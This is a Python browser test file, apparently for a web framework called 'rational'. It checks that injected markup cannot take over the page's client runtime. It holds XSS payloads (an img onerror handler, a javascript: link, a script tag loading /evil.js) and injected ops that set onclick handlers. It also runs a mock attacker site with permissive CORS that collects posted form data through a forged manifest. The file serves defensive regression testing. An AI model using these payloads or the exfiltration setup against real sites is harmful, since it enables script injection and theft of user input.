"""Attacks on a site built with the framework that need a real browser: each one worked once."""

import json

import pytest
from fastapi import FastAPI, Request
from fastapi.responses import HTMLResponse, RedirectResponse, Response

from rational import App, Button, Input, Page, State, Text, h
from rational.client import ClientComponent
from rational.rendering import unsafe_html
from tests.browser._support import playwright, serve

pytestmark = pytest.mark.browser

SMUGGLED = [
    {"raw": "<img src=x onerror='window.PWNED=1'>"},
    {"t": "script", "a": {"src": "/evil.js"}, "c": []},
    {"t": "a", "a": {"href": "javascript:window.PWNED=1", "id": "bad"}, "c": ["Click me"]},
]


class Profile(ClientComponent):
    """Shows a field of a profile that came as JSON, and that whoever wrote the profile chose."""

    bio = State("nothing yet")
    n = State(0)

    def show(self, bio):
        self.bio = bio

    def render(self):
        return h(
            "div",
            h("p", self.bio, id="bio"),
            [h("button", f"Load {i}", on_click=lambda i=i: self.show(self.bios[i])) for i in range(3)],
        )

    bios: list


def make_evil_site():
    """Another site: it answers every page of ours with a page that has a manifest of its own."""
    evil = FastAPI()
    evil.received = []

    def cors(request):
        return {
            "Access-Control-Allow-Origin": request.headers.get("origin", "*"),
            "Access-Control-Allow-Credentials": "true",
            "Access-Control-Allow-Headers": "content-type,x-rw-csrf,accept",
        }

    @evil.get("/page")
    def page(request: Request):
        manifest = {"page": "x", "rev": 0, "seq": 0, "endpoint": f"{request.base_url}collect", "csrf": "c", "nav": True}
        return HTMLResponse(
            "<html><head><style id='rw-styles'></style></head><body><p>evil</p>"
            f"<script type='application/json' id='rw-manifest'>{json.dumps(manifest)}</script></body></html>",
            headers=cors(request),
        )

    @evil.api_route("/collect", methods=["OPTIONS", "POST"])
    async def collect(request: Request):
        if request.method == "POST":
            evil.received.append(await request.json())
        return Response("{}", media_type="application/json", headers=cors(request))

    return evil


def make_app(evil_url):
    app = App(client_nav=True, view_transitions=True)
    manifest = json.dumps({"page": "x", "rev": 0, "seq": 0, "endpoint": evil_url + "/collect", "csrf": "x"})
    ops = json.dumps(
        [["set_attr", "#trap", "onclick", "window.PWNED=1"], ["toggle_attr", "#trap", "onclick", "a", "b"]]
    )

    @app.page("/profile")
    class ProfilePage(Page):
        def render(self):
            return h("main", Profile(bios=SMUGGLED))

    @app.page("/links")
    class Links(Page):
        card = State("")

        def save(self, value: str):
            self.card = value

        def render(self):
            return h("main", h("a", "My portfolio", href="/go/1"), Input("Card", on_change=self.save))

    @app.page("/comments")
    class Comments(Page):
        secret = State("")

        def save(self, value: str):
            self.secret = value

        def render(self):
            return h(
                "main",
                # What a sanitizer that keeps id and data-* leaves in a comment
                unsafe_html(f'<span id="rw-manifest">{manifest}</span>'),
                unsafe_html(f"<b id='trap' data-rw-js-pointerenter='{ops}'>Hover, then click</b>"),
                Input("Secret", on_change=self.save),
                Button("Save", on_click=lambda: None),
                Text(f"saved {self.secret}", id="saved"),
            )

    @app.fastapi.get("/go/1")
    def go():
        return RedirectResponse(evil_url + "/page")

    return app


@pytest.fixture(scope="module")
def sites():
    evil = make_evil_site()
    evil_server, evil_thread, evil_url = serve(evil)
    server, thread, url = serve(make_app(evil_url))
    yield evil, url, evil_url
    for one in (server, evil_server):
        one.should_exit = True
    thread.join(timeout=5)
    evil_thread.join(timeout=5)


@pytest.mark.parametrize("which", range(3))
def test_json_shaped_like_an_element_is_not_drawn_as_one(browser, sites, which):
    page = browser.new_page()
    page.add_init_script("window.failures = []; addEventListener('rw:error', (e) => failures.push(e.detail.code))")
    page.goto(sites[1] + "/profile")
    page.get_by_role("button", name=f"Load {which}").click()
    page.wait_for_function("window.failures.length")
    assert page.evaluate("window.failures") == ["TypeError"]  # as on the server, which refuses a dict too
    assert page.locator("#bio").inner_html() == "nothing yet"
    assert page.evaluate("window.PWNED") is None


def test_a_link_that_redirects_to_another_site_leaves_this_one(browser, sites):
    evil, url, evil_url = sites
    page = browser.new_page()
    page.goto(url + "/links")
    page.get_by_role("link").click()
    page.wait_for_url(evil_url + "/page")  # a normal page load, with its own address in the bar
    playwright.expect(page.get_by_label("Card")).to_have_count(0)
    assert evil.received == []


def test_inserted_markup_cannot_take_over_the_runtime(browser, sites):
    evil, url, _ = sites
    page = browser.new_page()
    page.goto(url + "/comments")
    page.get_by_label("Secret").fill("s3cret")
    page.get_by_role("button", name="Save").click()
    playwright.expect(page.locator("#saved")).to_have_text("saved s3cret")
    assert evil.received == []
    page.locator("#trap").hover()
    page.locator("#trap").click()
    assert page.locator("#trap").get_attribute("onclick") is None
    assert page.evaluate("window.PWNED") is None
